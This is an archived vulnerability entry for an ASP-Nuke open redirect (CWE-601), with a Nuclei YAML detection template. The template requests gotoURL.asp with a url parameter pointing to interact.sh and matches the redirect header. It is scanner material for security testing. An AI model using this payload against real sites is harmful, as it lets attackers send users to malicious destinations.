---
title: 'aspnuke-openredirect: ASP-Nuke - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ASP-Nuke
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aspnuke-openredirect.yaml
biupoc_url: https://poc.biu.life/ti/NN4CsP8PQSRXVL9iiVVxgtPFgcW_ycnauTkjDiGqNAaw5-z2khG3G_rYJYpagWJFwupaIfLxffSK--vYqbE
references:
- https://www.exploit-db.com/exploits/32580
- https://s4e.io/tools/asp-nuke-open-redirect
---

# aspnuke-openredirect: ASP-Nuke - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NN4CsP8PQSRXVL9iiVVxgtPFgcW_ycnauTkjDiGqNAaw5-z2khG3G_rYJYpagWJFwupaIfLxffSK--vYqbE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ASP-Nuke
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ASP-Nuke contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: aspnuke-openredirect

info:
  name: ASP-Nuke - Open Redirect
  author: pdteam
  severity: medium
  description: ASP-Nuke contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://packetstormsecurity.com/files/125931/ASP-Nuke-2.0.7-Open-Redirect.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: packetstorm,aspnuke,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/gotoURL.asp?url=interact.sh&id=43569"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*:\s*)(?:https?://|//)?(?:[a-zA-Z0-9\-_]*\.)?interact\.sh(?:\s*)$'
# digest: 4b0a00483046022100de140838a2fb40d84b13aff79517f77b33886ef1343424fd451589a6abf49399022100cbe63fca0a90437c6ecee93d54f6061c6ebdda52006f7d542ba65ce983774924:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspnuke-openredirect-asp-nuke-open-redirect.yaml`](../../pocs/2025/2025_aspnuke-openredirect-asp-nuke-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aspnuke-openredirect.yaml
- https://www.exploit-db.com/exploits/32580
- https://s4e.io/tools/asp-nuke-open-redirect
